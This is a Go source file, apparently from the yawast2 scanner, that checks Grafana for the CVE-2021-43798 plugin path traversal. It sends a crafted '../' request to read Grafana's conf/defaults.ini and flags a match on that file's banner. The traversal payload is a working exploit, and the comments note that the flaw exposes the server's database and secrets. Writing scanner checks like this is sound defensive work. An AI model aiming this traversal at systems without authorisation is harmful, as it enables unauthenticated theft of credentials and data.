package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(GrafanaTraversal{}) }

const ruleGrafanaTraversal = "app.grafana.cve-2021-43798"

var (
	// grafanaPage recognizes Grafana's pages: their boot data.
	grafanaPage = regexp.MustCompile(`grafanaBootData|"buildInfo":\{`)
	// grafanaDefaults is the first line of Grafana's conf/defaults.ini.
	grafanaDefaults = regexp.MustCompile(`#+ Grafana Configuration Defaults #+`)
	// grafanaPlugins are plugins every Grafana ships (any one will do).
	grafanaPlugins = []string{"alertlist", "text", "graph", "welcome"}
	// grafanaTraversal walks from a plugin's directory to the install's
	// configuration defaults (the Docker image's and the packages'
	// /usr/share/grafana).
	grafanaTraversal = strings.Repeat("../", 8) + "usr/share/grafana/conf/defaults.ini"
)

// GrafanaTraversal checks Grafana for CVE-2021-43798 (8.0.0 to 8.3.0): the
// route serving plugins' static files (/public/plugins/<plugin>/...) joins
// the rest of the path unchecked, so ../ reaches any file the server can
// read (its database and configuration, with their secrets), without
// signing in. It reads Grafana's own conf/defaults.ini through a plugin
// every Grafana ships: the file's banner in the answer is reported. It
// reads a file that holds no secrets; nothing changes. Validated on 8.2.6
// and 8.5.4 in test/labs/grafana.
type GrafanaTraversal struct{}

func (GrafanaTraversal) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.grafana-traversal",
		Name: "Grafana plugin path traversal (CVE-2021-43798)",
		Description: "On Grafana, asks for conf/defaults.ini through a bundled plugin's static files with ../: the " +
			"file's contents mean any file the server reads can be read without signing in. Reads one file.",
		Phase:         engine.PhaseActive,
		Affects:       []engine.Affected{{Product: "grafana", Versions: []string{"8.0.0 - 8.3.0"}}},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "grafana", "traversal", "disclosure"},
		Rules:         []string{ruleGrafanaTraversal},
	}
}

// grafanaBase is the base URL of the Grafana the collected pages show (or
// a redirect to its /login leads to), or nil.
func grafanaBase(ctx context.Context, env *engine.Env) *url.URL {
	var login *url.URL
	for _, ex := range pages(env) {
		if grafanaPage.Match(ex.Body) {
			return grafanaRoot(ex.Request.URL)
		}
		if loc := ex.Response.Header.Get("Location"); login == nil && ex.Response.StatusCode/100 == 3 && strings.HasSuffix(loc, "/login") {
			if u, err := ex.Request.URL.Parse(loc); err == nil && sameOrigin(u, env.Target) {
				login = u
			}
		}
	}
	if login == nil {
		return nil
	}
	ex, err := env.HTTP.Get(ctx, login.String())
	if err != nil || !grafanaPage.Match(ex.Body) {
		return nil
	}
	return grafanaRoot(login)
}

func grafanaRoot(u *url.URL) *url.URL {
	r := *u
	r.RawQuery, r.Fragment = "", ""
	if i := strings.Index(r.Path, "/login"); i >= 0 {
		r.Path = r.Path[:i+1]
	} else {
		r.Path = "/"
	}
	return &r
}

func (GrafanaTraversal) Run(ctx context.Context, env *engine.Env) error {
	base := grafanaBase(ctx, env)
	if base == nil {
		return nil
	}
	for _, plugin := range grafanaPlugins {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		// Sent as written: the ../ must reach the server.
		path := base.Path + "public/plugins/" + plugin + "/" + grafanaTraversal
		u := *base
		u.Path, u.RawPath = path, path
		ex, err := env.HTTP.Get(ctx, u.String())
		if err != nil || ex.Response.StatusCode != http.StatusOK {
			continue
		}
		m := grafanaDefaults.Find(ex.Body)
		if m == nil || bytes.Contains(ex.Body, []byte("grafanaBootData")) {
			continue
		}
		emitGrafana(env, ex, u.String(), string(m))
		return nil
	}
	return nil
}

func emitGrafana(env *engine.Env, ex *httpx.Exchange, u, highlight string) {
	ev := ex.Evidence()
	ev.Highlight = highlight
	ev.Data = map[string]string{"file": "/usr/share/grafana/conf/defaults.ini",
		"shown": "a bundled plugin's static path, with ../, served Grafana's configuration defaults"}
	env.Emit(finding.Finding{RuleID: ruleGrafanaTraversal, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: u, Method: http.MethodGet}, Evidence: ev})
}
